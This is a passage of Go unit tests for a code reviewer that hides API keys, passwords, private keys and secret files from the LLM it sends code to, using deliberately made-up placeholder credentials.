package review

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/antifailure/antifailure/engine/internal/change"
	"github.com/antifailure/antifailure/engine/internal/credentials"
	"github.com/antifailure/antifailure/engine/internal/model"
	"github.com/antifailure/antifailure/engine/internal/modelcall"
	"github.com/antifailure/antifailure/engine/internal/redact"
	"github.com/antifailure/antifailure/engine/internal/report"
	"github.com/antifailure/antifailure/engine/internal/secrets"
)

// Every key here is made up and is written in pieces, so that no whole one stands in
// this repository.
const (
	madeUpStripe = "sk_" + "live_" + "PLANTEDplantedPLANTED1234"
	madeUpGitHub = "gh" + "p_" + "PLANTEDplantedPLANTED1234567890abcdef"
	madeUpAWS    = "AK" + "IA" + "PLANTEDPLANTED12"
	madeUpAzure  = "Account" + "Key=" + "PLANTEDplantedPLANTED1234567890abcdefPLANTEDplantedPLANTED1234567890abcdefPLANTED1234Q=="
	madeUpPEM    = "-----BEGIN RSA " + "PRIVATE KEY-----"
	pemEnd       = "-----END RSA " + "PRIVATE KEY-----"
	pemLine      = "MIIEplantedPLANTEDplanted1234567890abcdefPLANTEDplantedPLANTED12"
	registered   = "marigold-orchard-plum-91"
)

// notReviewed begins the note on the lines of a change that a secret was hidden in.
const notReviewed = "these lines of the change could not be reviewed, because a value that can be a secret was hidden in them: "

// eachLine are the numbers of all the lines of a text.
func eachLine(text string) (out []int) {
	for i := range strings.Count(text, "\n") + 1 {
		out = append(out, i+1)
	}
	return out
}

// allNamed says that every line on which something was hidden holds a change that wrote
// all the lines, except a plain setting, and that a change which wrote none is not held.
func allNamed(t *testing.T, h *hider, file, text, clean string, numbers []int) {
	t.Helper()
	was, is, wrote := strings.Split(text, "\n"), strings.Split(clean, "\n"), change.File{Path: file}
	require.Len(t, is, len(was))
	number := func(i int) int {
		if numbers != nil {
			return numbers[i]
		}
		return i + 1
	}
	for i, l := range was {
		wrote.AddedLines = append(wrote.AddedLines, change.AddedLine{N: number(i), Text: l})
	}
	h.real = file
	h.hold(context.Background(), 0, change.File{Path: file}, nil)
	require.False(t, slices.ContainsFunc(h.places, func(p place) bool { return p.held }), text)
	h.hold(context.Background(), 0, wrote, nil)
	for i := range was {
		held := slices.ContainsFunc(h.places, func(p place) bool { return p.held && p.first <= number(i) && number(i) <= p.last })
		excused := isSettings(file) && h.isSecret(context.Background(), was[i])
		if !held && !isSettings(file) {
			excused = slices.ContainsFunc(h.places, func(p place) bool { return p.first == number(i) && h.isHarmless(p, was[i], true, was[i+1:]) })
		}
		if was[i] != is[i] && !excused && !held {
			t.Fatalf("line %d of %q became %q, and nothing names it", i+1, text, clean)
		}
	}
}

// asked runs one review against a real server and returns every byte the model got,
// and what the review said.
func asked(t *testing.T, provider string, reader FileReader, caps Caps, files ...change.File) (string, Result, error) {
	t.Helper()
	var mu sync.Mutex
	var got strings.Builder
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, _ := io.ReadAll(r.Body)
		// As the model reads it, without the escapes of JSON.
		var body struct {
			System   string
			Messages []struct{ Content string }
		}
		_ = json.Unmarshal(raw, &body)
		mu.Lock()
		defer mu.Unlock()
		got.WriteString(r.URL.String() + "\n" + body.System + "\n")
		for _, m := range body.Messages {
			got.WriteString(m.Content + "\n")
		}
		if provider == "anthropic" {
			_, _ = io.WriteString(w, `{"content":[{"type":"text","text":"[]"}]}`)
		} else {
			_, _ = io.WriteString(w, `{"choices":[{"message":{"content":"[]"}}]}`)
		}
	}))
	defer srv.Close()
	p, ok := model.Lookup(provider)
	require.True(t, ok)
	client := NewProviderClient(model.Config{Provider: p, Key: secrets.New("k"), Model: "m", BaseURL: srv.URL})
	res, err := reviewWith(client, reader, files, caps)
	mu.Lock()
	defer mu.Unlock()
	return got.String(), res, err
}

func lines(text string, added ...int) []change.AddedLine {
	var out []change.AddedLine
	all := strings.Split(text, "\n")
	for _, n := range added {
		out = append(out, change.AddedLine{N: n, Text: all[n-1]})
	}
	return out
}

// Each secret, in a file the change touches, on a line the change adds and on one that
// has been there for years, in each of the three ways a file is shown.
func TestReview_NoSecretOfAFileReachesTheModel(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct{ line, secret string }{
		"a Stripe key":                {`stripe.Key = "` + madeUpStripe + `"`, "PLANTED"},
		"a GitHub token in a comment": {"// use " + madeUpGitHub, "PLANTED"},
		"an AWS key id":               {`id := "` + madeUpAWS + `"`, "PLANTED"},
		"an Azure storage key":        {`dsn := "DefaultEndpointsProtocol=https;` + madeUpAzure + `"`, "PLANTED"},
		"a password in an address":    {`db := "postgres://app:tulipbulb@db/x"`, "tulipbulb"},
		"a short password":            {`password := "hunt3r"`, "hunt3r"},
		"a password with signs":       {`const dbPassword = 'P@ss, w0rd!'`, "w0rd"},
		"a typed password":            {`const password: string = "hunt3r"`, "hunt3r"},
		"a password that is passed":   {`conn.setPassword("hunt3r")`, "hunt3r"},
		"a password by its name":      {`env.Set("DB_PASSWORD", "hunt3r")`, "hunt3r"},
		"a compared password":         {`if password == "hunt3r" {`, "hunt3r"},
		"a token that is a word":      {`token = "correcthorsebattery"`, "correcthorse"},
		"a secret in a map":           {`{"client_secret": "0f9e8d7c6b5a"}`, "0f9e8d7c"},
		"a secret in a comment":       {`// secret = correcthorsebattery`, "correcthorse"},
		"a header":                    {`h := "Authorization: Bearer tulipbulbtulip"`, "tulipbulb"},
		"a value the run knows":       {`x := "` + registered + `"`, "marigold"},
	} {
		text := "package a\n\nfunc f() {\n\t" + c.line + "\n\tg()\n\n\n\n}\n"
		reader := fakeFileReader{content: map[string]string{"a.go": text}}
		small := DefaultCaps
		small.MaxFileBytes, small.ContextWindow = 10, 3
		for shown, one := range map[string]struct {
			reader FileReader
			caps   Caps
			added  int
		}{
			"on an added line":     {reader, DefaultCaps, 4},
			"on a line beside it":  {reader, DefaultCaps, 5},
			"in a file cut around": {reader, small, 5},
			"in added lines alone": {nil, DefaultCaps, 4},
		} {
			got, _, err := asked(t, "anthropic", one.reader, one.caps, change.File{Path: "a.go", AddedLines: lines(text, one.added)})
			require.NoError(t, err)
			require.NotContains(t, got, c.secret, "%s, %s", name, shown)
			require.Contains(t, got, "FILE: a.go", "the control: the file was sent")
		}
	}
}

// A private key stands on many lines, and a view can hold only some of them.
func TestReview_NoLineOfAPrivateKeyReachesTheModel(t *testing.T) {
	t.Parallel()
	var body []string
	for range 30 {
		body = append(body, pemLine)
	}
	key := madeUpPEM + "\n" + strings.Join(body, "\n") + "\n" + pemEnd
	small := DefaultCaps
	small.MaxFileBytes, small.ContextWindow = 10, 2
	for name, text := range map[string]string{
		"closed":       "a = `" + key + "`\nseen()\n",
		"never closed": "a = `" + madeUpPEM + "\n" + strings.Join(body, "\n") + "\n`\nseen()\n",
		"line by line": "a = \"" + strings.ReplaceAll(key, "\n", "\\n\" +\n  \"") + "\"\nseen()\n",
		"in one line":  "a = \"" + strings.ReplaceAll(key, "\n", `\n`) + "\"\nseen()\n",
	} {
		reader := fakeFileReader{content: map[string]string{"a.js": text}}
		last := strings.Count(text, "\n")
		for shown, one := range map[string]struct {
			reader FileReader
			caps   Caps
			added  []int
		}{
			"whole": {reader, DefaultCaps, []int{last}}, "cut around": {reader, small, []int{last}}, "alone": {nil, DefaultCaps, []int{min(12, last-1), last}},
		} {
			got, _, err := asked(t, "openai", one.reader, one.caps, change.File{Path: "a.js", AddedLines: lines(text, one.added...)})
			require.NoError(t, err)
			require.NotContains(t, got, "planted", "%s, %s", name, shown)
			require.Contains(t, got, "seen()", "%s, %s", name, shown)
		}
	}
}

// samples is one made up key for each shape that the check for committed keys knows,
// under the shape's own prefix. The tail is the longest that any of them asks for.
func samples(t *testing.T) map[string]string {
	t.Helper()
	source, err := os.ReadFile(filepath.Join("..", "..", "pkg", "livekey", "livekey.go"))
	require.NoError(t, err)
	table := string(source)
	table = table[strings.Index(table, "var patterns = []pattern{"):]
	table = table[:strings.Index(table, "\n}\n")]
	const letters = "Ab9Cd8Ef7Gh6Jk5Lm4Np3Qr2St1Uv0Wx9Yz8Ba7Dc6Fe5Hg4Kj3Ml2Pn1Rq0Ts9Vu8Xw7Zy6Ab5Cd4Ef3Gh2Jk1"
	out := map[string]string{}
	rows := regexp.MustCompile(`provider: "([^"]+)", prefix: (?:"([^"]+)"|pemHeaderFor\("(\w+)"\)|(pemPrivateKeyHeader))`).FindAllStringSubmatch(table, -1)
	require.Equal(t, strings.Count(table, "provider: "), len(rows), "a shape of the detector is written in a way that this test does not read")
	for _, m := range rows {
		prefix, tail := m[2], letters
		switch {
		case m[3] != "" || m[4] != "":
			prefix = "-----BEGIN " + strings.TrimLeft(m[3]+" ", " ") + "PRIVATE KEY-----"
			tail = "\n" + letters[:64] + "\n" + letters[:64] + "\n" + strings.Replace(prefix, "BEGIN", "END", 1)
			if m[1] == "GCP service account key" {
				tail += "\n robot@x.iam.gserviceaccount.com"
			}
		case prefix == "AKIA":
			tail = strings.ToUpper(letters)[:16]
		case prefix == "AC":
			tail = "0f9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c"
		case prefix == "sbp_":
			tail = "0f9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c0f9e8d7c"
		case prefix == "AIza":
			tail = letters[:35]
		case prefix == "npm_":
			tail = letters[:36]
		case prefix == "SG.":
			tail = letters[:43] + "." + letters[:43]
		case strings.HasSuffix(prefix, "="):
			tail = letters[:86] + "=="
		}
		out[m[1]+" "+prefix] = prefix + tail
	}
	return out
}

// What the check for committed keys calls a key is what the reviewer hides. The rows
// are read from the detector's own table, so a new one is tested on the day it is
// added.
func TestReview_HidesEveryShapeThatTheCheckForCommittedKeysReports(t *testing.T) {
	t.Parallel()
	found := 0
	for name, key := range samples(t) {
		text := "package a\n\nvar x = `" + key + "`\nseen()\n"
		last := strings.Count(text, "\n")
		if hits, ok := credentials.Lines(context.Background(), []byte(text), "a.go"); ok && len(hits) > 0 {
			found++
		} else {
			require.Contains(t, name, "Postmark", "the control: the check does not report %s", name)
			continue
		}
		_, tail, _ := strings.Cut(key, "\n")
		if tail == "" {
			tail = key[len(key)-20:]
		}
		for _, line := range strings.Split(tail, "\n") {
			if strings.HasPrefix(line, "-----") || strings.Contains(line, "robot@") {
				continue
			}
			got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{"a.go": text}}, DefaultCaps,
				change.File{Path: "a.go", AddedLines: lines(text, last)})
			require.NoError(t, err)
			require.NotContains(t, got, line, name)
			require.Contains(t, got, "seen()", name)
			require.Regexp(t, `hidden (?:whole )?from the code reviewer's model,(?s:.*)a\.go:3|lines? of a\.go from line 3 w`, strings.Join(res.Notes, "\n"), name)
		}
	}
	require.Greater(t, found, 25)
}

// Code that handles secrets is what a reviewer is most needed for. It has names of
// secrets on every line and none of them is a value.
func TestReview_CodeAboutSecretsIsStillShown(t *testing.T) {
	t.Parallel()
	for name, text := range map[string]string{
		"a.ts": "const token = await readAccessToken(user)\nconst apiKey = process.env.OPENAI_API_KEY\nconst accessToken = response.data.accessToken\ntype Login = { password: string, refreshToken: CredentialValue }\nif (password === '') throw e\nconst url = `x?token=${accessToken}`\nheaders.set('Authorization', `Bearer ${accessToken}`)",
		"a.go": "token := cfg.Credentials.AccessToken\nif clientSecret == expectedClientSecret {\napiKey: configuration.APIKeyValue,\npasswordHash := bcryptHashPassword(password)\nreturn \"password\", nil",
		"a.py": "token = generate_access_token(user)\nself.client_secret = settings.CLIENT_SECRET_VALUE\nd['password'] = form.cleaned_password_value",
	} {
		n := strings.Count(text, "\n") + 1
		got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{name: text}}, DefaultCaps, change.File{Path: name, AddedLines: lines(text, n)})
		require.NoError(t, err)
		for i, line := range strings.Split(text, "\n") {
			require.Contains(t, got, fmt.Sprintf("%d: %s\n", i+1, line), name)
		}
		require.Empty(t, res.Notes, name)
	}
}

func TestReview_TheLinesStayWhereTheyAreAndTheReportSaysWhatWasHidden(t *testing.T) {
	t.Parallel()
	text := "a := `" + madeUpPEM + "\n" + pemLine + "\n" + pemEnd + "`\nb := \"" + registered + "\"\nc := \"" + registered + "\"\nlast()"
	got, res, err := asked(t, "openai", fakeFileReader{content: map[string]string{"a.go": text}}, DefaultCaps, change.File{Path: "a.go", AddedLines: lines(text, 6)})
	require.NoError(t, err)
	require.Contains(t, got, "+ 6: last()")
	require.Contains(t, got, "  1: a := `[hidden-2]\n  2: [hidden-2]\n  3: [hidden-2]`\n  4: b := \"[hidden-1]\"\n  5: c := \"[hidden-1]\"\n")
	require.Equal(t, []string{
		"1 value that looks like a secret was hidden from the code reviewer's model, at a.go:4, a.go:5. It could not judge what depends on them",
		"3 lines of a.go from line 1 were hidden as a key and were not reviewed",
	}, res.Notes)

	// Shown as added lines alone, the numbers are still the file's own.
	_, res, err = asked(t, "openai", nil, DefaultCaps, change.File{Path: "a.go", AddedLines: lines(text, 5, 6)})
	require.NoError(t, err)
	require.Equal(t, []string{notReviewed + "a.go:5"}, res.Notes)
}

func TestReview_AKeyInAPathLeavesNeitherToTheModelNorIntoTheReport(t *testing.T) {
	t.Parallel()
	name := "keys/" + madeUpGitHub + "/" + registered + "/a.go"
	client := &fakeClient{t: t, reply: `[{"category":"correctness","file":"keys/[hidden-2]/[hidden-1]/a.go","line":1,"title":"wrong","explanation":"","suggested_fix":""}]`}
	res, err := reviewWith(client, fakeFileReader{content: map[string]string{name: "x := 1\n"}}, []change.File{{Path: name, AddedLines: lines("x := 1", 1)}}, DefaultCaps)
	require.NoError(t, err)
	said, _ := json.Marshal(res)
	for _, text := range []string{client.gotUser, string(said)} {
		require.NotContains(t, text, "PLANTED")
		require.NotContains(t, text, "marigold")
	}
	require.Contains(t, client.gotUser, "x := 1", "the control: the file was read by its real name")
	require.Len(t, res.Findings, 1)
	require.Equal(t, "keys/[hidden-2]/[hidden-1]/a.go:1", res.Findings[0].Where)
}

// The marks of a name count in the answer too, also when the value has no digit and is looked
// for nowhere else.
func TestReview_AFileIsCalledByItsCleanName(t *testing.T) {
	t.Parallel()
	name := "keys/" + shapedKey + "/a.go"
	client := &fakeClient{t: t, reply: `[{"category":"correctness","file":"keys/[hidden-1]/a.go","line":1,"title":"wrong","explanation":"","suggested_fix":""}]`}
	res, err := reviewWith(client, fakeFileReader{content: map[string]string{name: "x := 1\n"}}, []change.File{{Path: name, AddedLines: lines("x := 1", 1)}}, DefaultCaps)
	require.NoError(t, err)
	require.Contains(t, client.gotUser, "FILE: keys/[hidden-1]/a.go (")
	require.Len(t, res.Findings, 1)
	require.Equal(t, "keys/[hidden-1]/a.go:1", res.Findings[0].Where)
}

// A command that does not end hides all that follows, once and on the lines it stands on.
func TestReview_ACommandThatDoesNotEndIsWrittenOnce(t *testing.T) {
	t.Parallel()
	for _, c := range [][2]string{
		{"a.php", "pAss,0000=`000000000000\n0000000000"},
		{"a.php", "a, password = 1, `rosebud\nb, password = 1, 'orchard'\nplum"},
		{"a.php", "password = f(`rosebud\norchard"},
		{"a.sh", "password=\"${X:-`rosebud\norchard"},
		{"a.php", "password = `${f(`rosebud`)}orchard`; pay()\nx"},
		{"a.py", "a, password = 1, \"\"\"rosebud\nb, password = 1, 2\nplum\"\"\"\nrun()"},
		{"a.php", "password = f(`rosebud " + strings.Repeat("orchard ", 100) + "\nplum"},
		{"a.php", "password = \"a${f(`rosebud}orchard\"; pay()\nplum"},
		{"a.php", "password = \"a${f(`rosebud}orchard${x}\"; pay()\nplum"},
	} {
		clean, ok := newHider(nil).cleanFile(t.Context(), c[0], c[1], nil)
		require.True(t, ok, c[1])
		require.Equal(t, strings.Count(c[1], "\n"), strings.Count(clean, "\n"), "%q became %q", c[1], clean)
		for _, word := range []string{"rosebud", "orchard", "plum", "0000000000"} {
			require.NotContains(t, clean, word, "%q", c[1])
		}
	}
}

// A line that stands in the text of a list above it is no list of its own.
func TestReview_ALineInATextOfAListIsPassedOver(t *testing.T) {
	t.Parallel()
	var values []string
	hide := func(s string, from, to int) string { values = append(values, s[from:to]); return "#" }
	require.Equal(t, "a, password := 1, `#`\nrun()", tuples("a, password := 1, `rosebud\npassword, b := 'orchard', 1\nplum`\nrun()", &codeReader{name: "a.go"}, hide))
	require.Equal(t, []string{"rosebud\npassword, b := 'orchard', 1\nplum"}, values)
}

// A model saw marks. What it writes is still not trusted: a value it guessed, or a key
// it made up, must not stand in the report.
func TestReview_AnAnswerBringsNoKeyIntoTheReport(t *testing.T) {
	t.Parallel()
	text := `password := "hunt3r"` + "\nuse(password)"
	for _, field := range []string{"title", "explanation", "suggested_fix"} {
		entry := map[string]any{"category": "security", "file": "a.go", "line": 2, "title": "t"}
		entry[field] = "do not write hunt3r or " + madeUpStripe + " here"
		reply, _ := json.Marshal([]any{entry})
		client := &fakeClient{t: t, reply: string(reply)}
		res, err := reviewWith(client, fakeFileReader{content: map[string]string{"a.go": text}}, []change.File{{Path: "a.go", AddedLines: lines(text, 2)}}, DefaultCaps)
		require.NoError(t, err)
		require.Len(t, res.Findings, 1, field)
		said, _ := json.Marshal(res)
		require.NotContains(t, string(said), "hunt3r", field)
		require.NotContains(t, string(said), "PLANTED", field)
		require.Contains(t, string(said), "do not write [hidden-1] or", field)
	}
}

func TestReview_AFileMadeToHoldSecretsIsNotSentAndIsNamed(t *testing.T) {
	t.Parallel()
	account := `{"type": "service_account", "private_key": "` + madeUpPEM + `", "project_id": "orchard"}`
	for name, text := range map[string]string{
		".env": "PASSWORD=orchard9", "deploy/.env.production": "PASSWORD=orchard9", ".env.staging.local": "# orchard\n\nAPI_KEY=orchard99\nDB_PASS=x,orchard=9\r\nA=" + madeUpStripe, ".env.eu.7": "SECRET_KEY_BASE=orchard9", "app.env": "app.jwt-secret=orchard9", ".npmrc": "password=orchard9",
	} {
		got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{name: text, "b.go": "seen()"}}, DefaultCaps,
			change.File{Path: name, AddedLines: lines(text, eachLine(text)...)}, change.File{Path: "b.go", AddedLines: lines("seen()", 1)})
		require.NoError(t, err)
		require.NotContains(t, got, "orchard", name)
		require.NotContains(t, got, name)
		require.Contains(t, got, "seen()", "the control")
		require.Contains(t, strings.Join(res.Notes, "\n"), "so these were not reviewed: "+name)
		require.False(t, slices.ContainsFunc(res.Notes, report.HoldsBack), "%s: %v", name, res.Notes)
	}

	// The key of a robot user, and a file with a line that is more than a secret, hold.
	for name, text := range map[string]string{
		"conf/robot.json": account, "google-key.json": account, ".npmrc": "password=orchard\nregistry=https://orchard.test/",
		"a/.pgpass": "db:5432:shop:app:orchard", ".pypirc": "[orchard]",
	} {
		got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{name: text}}, DefaultCaps, change.File{Path: name, AddedLines: lines(text, eachLine(text)...)})
		require.NoError(t, err)
		require.Empty(t, got, name)
		require.Contains(t, strings.Join(res.Notes, "\n"), "they were not reviewed: "+name)
		require.True(t, slices.ContainsFunc(res.Notes, report.HoldsBack), "%s: %v", name, res.Notes)
	}
	// Whoever commits a private key hears of it.
	key := madeUpPEM + "\n" + pemLine + "\n" + pemEnd
	got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{"tls/server.pem": key}}, DefaultCaps, change.File{Path: "tls/server.pem", AddedLines: lines(key, 1, 2, 3)})
	require.NoError(t, err)
	require.Empty(t, got)
	require.Contains(t, strings.Join(res.Notes, "\n"), "they were not reviewed: tls/server.pem")

	got, _, err = asked(t, "anthropic", nil, DefaultCaps, change.File{Path: ".env", AddedLines: lines("SECRET=orchard9", 1)})
	require.NoError(t, err)
	require.Empty(t, got, "with nothing left to show, no model is asked")
}

// Text of two bytes a character cannot be read by any rule, so nobody can say that it
// holds no key.
func TestReview_AFileThatCannotBeCleanedIsNotSent(t *testing.T) {
	t.Parallel()
	wide := "s\x00k\x00_\x00orchard"
	got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{"a.go": wide, "b.go": "seen()"}}, DefaultCaps,
		change.File{Path: "a.go", AddedLines: lines(wide, 1)}, change.File{Path: "b.go", AddedLines: lines("seen()", 1)})
	require.NoError(t, err)
	require.NotContains(t, got, "orchard")
	require.Contains(t, got, "seen()")
	require.Contains(t, strings.Join(res.Notes, "\n"), "they were not reviewed: a.go")
}

// What stands in a file that is not sent after all is not counted as hidden.
func TestReview_AFileOverTheBudgetIsNotCountedAsHidden(t *testing.T) {
	t.Parallel()
	small := DefaultCaps
	small.MaxContextBytes, small.MaxParts = 40, 1
	one, two := "first()\nsecond()", `x := "`+registered+`"`
	_, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{"a.go": one, "b.go": two}}, small,
		change.File{Path: "a.go", AddedLines: lines(one, 1, 2)}, change.File{Path: "b.go", AddedLines: lines(two, 1)})
	require.NoError(t, err)
	require.Len(t, res.Notes, 1)
	require.Contains(t, res.Notes[0], "did not send the remaining 1")
}

// Whoever writes a change can make code look like a file of secrets. Code that only
// looks like one is cleaned and shown like any other.
func TestReview_CodeCannotHideAsAFileOfSecrets(t *testing.T) {
	t.Parallel()
	for name, text := range map[string]string{
		"src/pay.go":         "// \"type\": \"service_account\"\npay(tulip)",
		"src/pay.json":       `{"steps": [{"type": "service_account", "private_key": "x"}], "run": "tulip"}`,
		"src/two.json":       `{"type": "service_account", "private_key": "x"} {"run": "tulip"}`,
		"src/case.json":      `{"Type": "service_account", "private_key": "` + madeUpPEM + `", "project_id": "tulip"}`,
		"src/beside.json":    `{"type": "service_account", "private_key": "` + madeUpPEM + `", "run": "tulip"}`,
		"src/inside.json":    `{"type": "service_account", "private_key": "` + madeUpPEM + `", "client_id": {"run": "tulip"}}`,
		"src/nohead.json":    `{"type": "service_account", "private_key": "x", "project_id": "tulip"}`,
		"src/nokey.json":     `{"type": "service_account", "run": "tulip"}`,
		"src/.env.js":        "pay(tulip)",
		".env.ts":            "pay(tulip)",
		"app.env.py":         "pay(tulip)",
		".env.sh":            "export A=tulip",
		"deploy/.env.ps1":    "Pay tulip",
		".env.d/pay.go":      "pay(tulip)",
		"service-account.go": "pay(tulip)",
		"google-pay.json":    `{"run": "tulip"}`,
	} {
		got, res, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{name: text}}, DefaultCaps,
			change.File{Path: name, AddedLines: lines(text, strings.Count(text, "\n")+1)})
		require.NoError(t, err)
		require.Contains(t, got, "tulip", name)
		require.NotContains(t, strings.Join(res.Notes, "\n"), "files made to hold secrets", name)
	}
}

// Whatever hides a line of a change, the line is named as one that nobody reviewed.
func TestReview_AHiddenLineOfTheChangeIsNamedWhateverHidIt(t *testing.T) {
	t.Parallel()
	known := redact.New()
	known.Register("pay(tulip); pay(rose)")
	for text, by := range map[string]*redact.Redactor{
		"f(`" + madeUpAzure + "`); pay(tulip)": redact.NewWithRules(nil),
		"  pay(tulip); pay(rose)":              known,
		"x = 1; pay(tulip); pay(rose)":         known,
		"password = \"hunt3r\"":                nil,
		"a := \"" + madeUpGitHub + "\"":        nil,
	} {
		for _, reader := range []FileReader{nil, fakeFileReader{content: map[string]string{"a.go": "a()\n" + text + "\nb()"}}} {
			client := &fakeClient{t: t, reply: "[]"}
			res, err := reviewed(t.Context(), client, reader, by, []change.File{{Path: "a.go", AddedLines: lines("a()\n"+text, 1, 2)}}, report.LevelWarn, DefaultCaps)
			require.NoError(t, err)
			require.Contains(t, client.gotUser, "[hidden-1]", text)
			require.Contains(t, res.Notes, notReviewed+"a.go:2", text)
			require.True(t, report.HoldsBack(notReviewed+"a.go:2"))
		}
	}
}

// Whatever stands between the two ends of a key is hidden with it, so all of it is
// named each time, and nobody has to tell a key from code that is dressed up as one.
func TestReview_AKeyIsHiddenAndNamedAsAWhole(t *testing.T) {
	t.Parallel()
	const other = "were hidden as a key and were not reviewed"
	whole := madeUpPEM + "\n" + pemLine + "\nadmin=1\ndestroy2\ndisableAuth2;\npay(tulip)\nQ2x=\n" + pemEnd
	for text, want := range map[string]struct{ left, said string }{
		"a()\nconst key = `" + whole + "`.trim()\nb()": {
			"a()\nconst key = `[hidden-1]" + strings.Repeat("\n[hidden-1]", 7) + "`.trim()\nb()", "8 lines of a.js from line 2 " + other},
		"secret = `" + whole + "`":                                      {"secret = `[hidden-1]" + strings.Repeat("\n[hidden-1]", 7) + "`", "8 lines of a.js from line 1 " + other},
		`k = "` + madeUpPEM + `\n` + pemLine + `\n` + pemEnd + `"; b()`: {`k = "[hidden-1]"; b()`, "1 line of a.js from line 1 was hidden as a key and was not reviewed"},
		"a()\n" + madeUpPEM + "\n" + pemLine + "\nb()":                  {"a()\n[hidden-1]\n[hidden-1]\nb()", "2 lines of a.js from line 2 were hidden as a key and were not reviewed"},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), "a.js", text, nil)
		require.True(t, ok)
		require.Equal(t, want.left, clean)
		require.Equal(t, []string{want.said}, h.said())
	}

	// In added lines alone, the numbers are the file's own.
	h := newHider(nil)
	f := change.File{Path: "a.js", AddedLines: []change.AddedLine{{N: 70}, {N: 71}, {N: 72}, {N: 73}}}
	_, ok := h.added(context.Background(), f, "a()\n"+madeUpPEM+"\n"+pemLine+"\n"+pemEnd)
	require.True(t, ok)
	require.Equal(t, []string{"3 lines of a.js from line 71 were hidden as a key and were not reviewed"}, h.said())
}

// A text in backticks is hidden to its end, wherever in it the secret stands.
func TestReview_ALongPasswordIsHiddenToItsEnd(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct{ file, text, left string }{
		"an empty first line":     {"a.js", "password = `\nrosebud9\n`\npay(tulip)", "password = `[hidden-1]\n[hidden-1]\n[hidden-1]`\npay(tulip)"},
		"on the second line":      {"a.go", "password := `one two\nrosebud9`\npay(tulip)", "password := `[hidden-1]\n[hidden-1]`\npay(tulip)"},
		"handed to a function":    {"a.ts", "setPassword(`\nrosebud9`)\npay(tulip)", "setPassword(`[hidden-1]\n[hidden-1]`)\npay(tulip)"},
		"a backtick in it":        {"a.js", "password = `x\\`rose bud, nine`\npay(tulip)", "password = `[hidden-1]`\npay(tulip)"},
		"no end, and the first":   {"a.js", "password = `rosebud9\n// a word\npay(tulip)", "password = `[hidden-1]\n// a word\npay(tulip)"},
		"no end, and the second":  {"a.js", "password = `\n\n  rosebud9\npay(tulip)", "password = `[hidden-1]\n[hidden-1]\n[hidden-1]\npay(tulip)"},
		"a backslash in Go":       {"a.go", "password := `rose bud, nine\\`\npay(tulip, `x`)", "password := `[hidden-1]`\npay(tulip, `x`)"},
		"a file of no known kind": {"a.astro", "password = `\nrosebud9\n`\npay(tulip)", "password = [hidden-2]\n[hidden-1]\n[hidden-1]`\npay(tulip)"},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), c.file, c.text, nil)
		require.True(t, ok, name)
		// The redactor's own rule can take the quotes with it.
		quotes := regexp.MustCompile("`?\\[hidden-\\d\\]`?")
		require.Equal(t, quotes.ReplaceAllString(c.left, "#"), quotes.ReplaceAllString(clean, "#"), name)
		allNamed(t, h, c.file, c.text, clean, nil)
	}

	// One that goes on for half a file is hidden as far as a secret goes, and all of
	// that is named.
	h := newHider(nil)
	clean, ok := h.file(context.Background(), "a.js", "password = `"+strings.Repeat("\npay(tulip)", 60)+"`", nil)
	require.True(t, ok)
	require.Equal(t, 21, strings.Count(clean, "pay(tulip)"))
	require.Contains(t, strings.Join(h.said(), "\n"), "and 35 more lines")
}

// A text in backticks can go on for as long as nobody closes it, over comments and code.
func TestReview_AnOpenBacktickHidesNoCode(t *testing.T) {
	t.Parallel()
	text := "password = `hunt3r\n// it's `here`\npay(tulip)\nx = `\nsecret = `rosebud9"
	got, _, err := asked(t, "anthropic", fakeFileReader{content: map[string]string{"a.js": text}}, DefaultCaps, change.File{Path: "a.js", AddedLines: lines(text, 3)})
	require.NoError(t, err)
	require.Contains(t, got, "+ 3: pay(tulip)")
	require.Contains(t, got, "here`")
	require.NotContains(t, got, "hunt3r")
	require.NotContains(t, got, "rosebud")
}

// Secrets that stand without quotes, or without a sign before them.
func TestReview_HidesAPasswordInSQLAndInFilesWithoutQuotes(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct{ file, text, left string }{
		"SQL":                     {"a.sql", "ALTER ROLE app PASSWORD 'hunt3r';", "ALTER ROLE app PASSWORD '#';"},
		"SQL with a quote in it":  {"a.sql", "ALTER ROLE app PASSWORD 'hun''t3r';", "ALTER ROLE app PASSWORD '#';"},
		"SQL of MySQL":            {"a.go", `q := "CREATE USER a IDENTIFIED BY 'hunt3r'"`, `q := "CREATE USER a IDENTIFIED BY '#'"`},
		"a shell":                 {"a.sh", "export DB_PASSWORD=hunt3r B=1", "export DB_PASSWORD=# B=1"},
		"an environment":          {"a.env.txt", "PGPASSWD=hunt3r", "PGPASSWD=#"},
		"YAML":                    {"a.yml", "db:\n  password: two w0rds # ours\n  host: x", "db:\n  password: # # ours\n  host: x"},
		"YAML on the lines below": {"a.yaml", "db:\n  password: |\n    hunt3r\n  host: x", "db:\n  password: |\n#\n  host: x"},
		"PHP":                     {"a.php", "# it's\n$password = hunt3r;", "# it's\n$password = #"},
		"Vue":                     {"a.vue", "<!-- it's password=hunt3r -->", "<!-- it's password=# -->"},
		"a token in PHP":          {"a.php", "$token = readAccessToken($user);", "$token = readAccessToken($user);"},
		"a default in a shell":    {"a.sh", `A_SECRET="${X:-hunt3r}"`, `A_SECRET="#"`},
	} {
		h := newHider(nil)
		clean, ok := h.file(context.Background(), c.file, c.text, nil)
		require.True(t, ok, name)
		require.Equal(t, c.left, marks.ReplaceAllString(clean, "#"), name)
	}
	for file, text := range map[string]string{
